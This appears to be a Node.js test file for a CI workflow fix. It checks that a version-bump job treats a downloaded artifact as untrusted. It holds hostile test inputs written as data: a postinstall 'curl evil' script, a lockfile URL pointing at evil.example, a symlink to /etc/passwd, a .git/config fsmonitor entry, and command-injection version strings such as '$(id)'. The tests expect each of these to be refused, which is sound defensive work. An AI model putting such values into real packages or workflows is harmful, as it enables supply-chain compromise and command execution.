// Tests for the asgard 01a25ed7 scan fix: the write-token job in
// bump-package-version.yml treats the artifact as untrusted. The verification
// step is extracted from the workflow and run for real against fixtures.
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const require = createRequire(path.join(root, 'package.json'));
const yaml = require('js-yaml');
const wf = yaml.load(fs.readFileSync(path.join(root, '.github/workflows/bump-package-version.yml'), 'utf8'));
const job = wf.jobs['bump-version'];
const step = name => job.steps.find(s => s.name === name);

describe('01a25ed7-asgard-0001: bump-version job structure', () => {
  test('checkout does not persist the token and the artifact is not extracted into the checkout', () => {
    const checkout = job.steps.find(s => String(s.uses || '').startsWith('actions/checkout'));
    assert.equal(checkout.with['persist-credentials'], false);
    const download = step('Download bumped files');
    assert.notEqual(download.with.path, '.');
    assert.match(download.with.path, /runner\.temp/);
    const names = job.steps.map(s => s.name);
    assert.ok(names.indexOf('Copy only expected files') > names.indexOf('Download bumped files'));
    assert.ok(names.indexOf('Copy only expected files') < names.indexOf('Create branch and commit changes'));
  });
  test('the token reaches only the push and pull-request steps', () => {
    for (const s of job.steps) {
      const uses = JSON.stringify(s.env || {});
      const holdsToken = /GITHUB_TOKEN/.test(uses);
      const allowed = ['Push branch', 'Create pull request'].includes(s.name);
      assert.equal(holdsToken, allowed, `${s.name} token exposure`);
      assert.doesNotMatch(String(s.run || ''), /gh auth login/);
    }
  });
});

describe('01a25ed7-asgard-0001: the artifact check runs against fixtures', () => {
  const script = step('Copy only expected files').run;
  const lock = version => ({
    name: 'x',
    version,
    lockfileVersion: 3,
    packages: { '': { name: 'x', version, dependencies: { a: '1.0.0' } }, 'node_modules/a': { version: '1.0.0', resolved: 'https://registry.npmjs.org/a/-/a-1.0.0.tgz' } },
  });
  const pkg = version => ({ name: 'x', version, dependencies: { a: '1.0.0' } });
  const run = ({ mutate, version = 'v1.0.1' } = {}) => {
    const base = fs.mkdtempSync(path.join(os.tmpdir(), 'a25ed7-'));
    const ws = path.join(base, 'ws');
    const temp = path.join(base, 'tmp');
    const art = path.join(temp, 'bumped');
    fs.mkdirSync(ws, { recursive: true });
    fs.mkdirSync(art, { recursive: true });
    fs.writeFileSync(path.join(ws, 'package.json'), JSON.stringify(pkg('1.0.0')));
    fs.writeFileSync(path.join(ws, 'package-lock.json'), JSON.stringify(lock('1.0.0')));
    fs.writeFileSync(path.join(ws, 'package.json.keep'), 'keep');
    fs.writeFileSync(path.join(art, 'package.json'), JSON.stringify(pkg('1.0.1')));
    fs.writeFileSync(path.join(art, 'package-lock.json'), JSON.stringify(lock('1.0.1')));
    fs.writeFileSync(path.join(art, 'oobee-client-scanner.js'), '// scanner');
    fs.writeFileSync(path.join(art, 'oobee-client-scanner.js.sha384'), 'sha');
    if (mutate) mutate({ art, ws });
    const r = spawnSync('bash', ['-c', script], {
      env: { PATH: process.env.PATH, RUNNER_TEMP: temp, GITHUB_WORKSPACE: ws, NEW_VERSION: version },
      encoding: 'utf8',
    });
    return { ...r, ws };
  };

  test('the expected files with only a version change are copied', () => {
    const r = run();
    assert.equal(r.status, 0, r.stderr);
    assert.equal(JSON.parse(fs.readFileSync(path.join(r.ws, 'package.json'), 'utf8')).version, '1.0.1');
    assert.equal(fs.readFileSync(path.join(r.ws, 'oobee-client-scanner.js'), 'utf8'), '// scanner');
  });
  test('an extra file or directory, such as .git/config, is refused and nothing is copied', () => {
    const r = run({ mutate: ({ art }) => { fs.mkdirSync(path.join(art, '.git')); fs.writeFileSync(path.join(art, '.git', 'config'), '[core]\nfsmonitor=x'); } });
    assert.notEqual(r.status, 0);
    assert.equal(fs.existsSync(path.join(r.ws, 'oobee-client-scanner.js')), false);
  });
  test('a symlink in place of an expected file is refused', () => {
    const r = run({ mutate: ({ art }) => { fs.rmSync(path.join(art, 'oobee-client-scanner.js')); fs.symlinkSync('/etc/passwd', path.join(art, 'oobee-client-scanner.js')); } });
    assert.notEqual(r.status, 0);
  });
  test('a changed dependency, script or resolved URL is refused', () => {
    const badPkg = run({ mutate: ({ art }) => fs.writeFileSync(path.join(art, 'package.json'), JSON.stringify({ ...pkg('1.0.1'), scripts: { postinstall: 'curl evil' } })) });
    assert.notEqual(badPkg.status, 0);
    const badLock = run({ mutate: ({ art }) => { const l = lock('1.0.1'); l.packages['node_modules/a'].resolved = 'https://evil.example/a.tgz'; fs.writeFileSync(path.join(art, 'package-lock.json'), JSON.stringify(l)); } });
    assert.notEqual(badLock.status, 0);
  });
  test('a version that does not match the job output, or is not a version, is refused', () => {
    assert.notEqual(run({ version: 'v9.9.9' }).status, 0);
    assert.notEqual(run({ version: '1.0.1; curl evil' }).status, 0);
    assert.notEqual(run({ version: '$(id)' }).status, 0);
  });
});
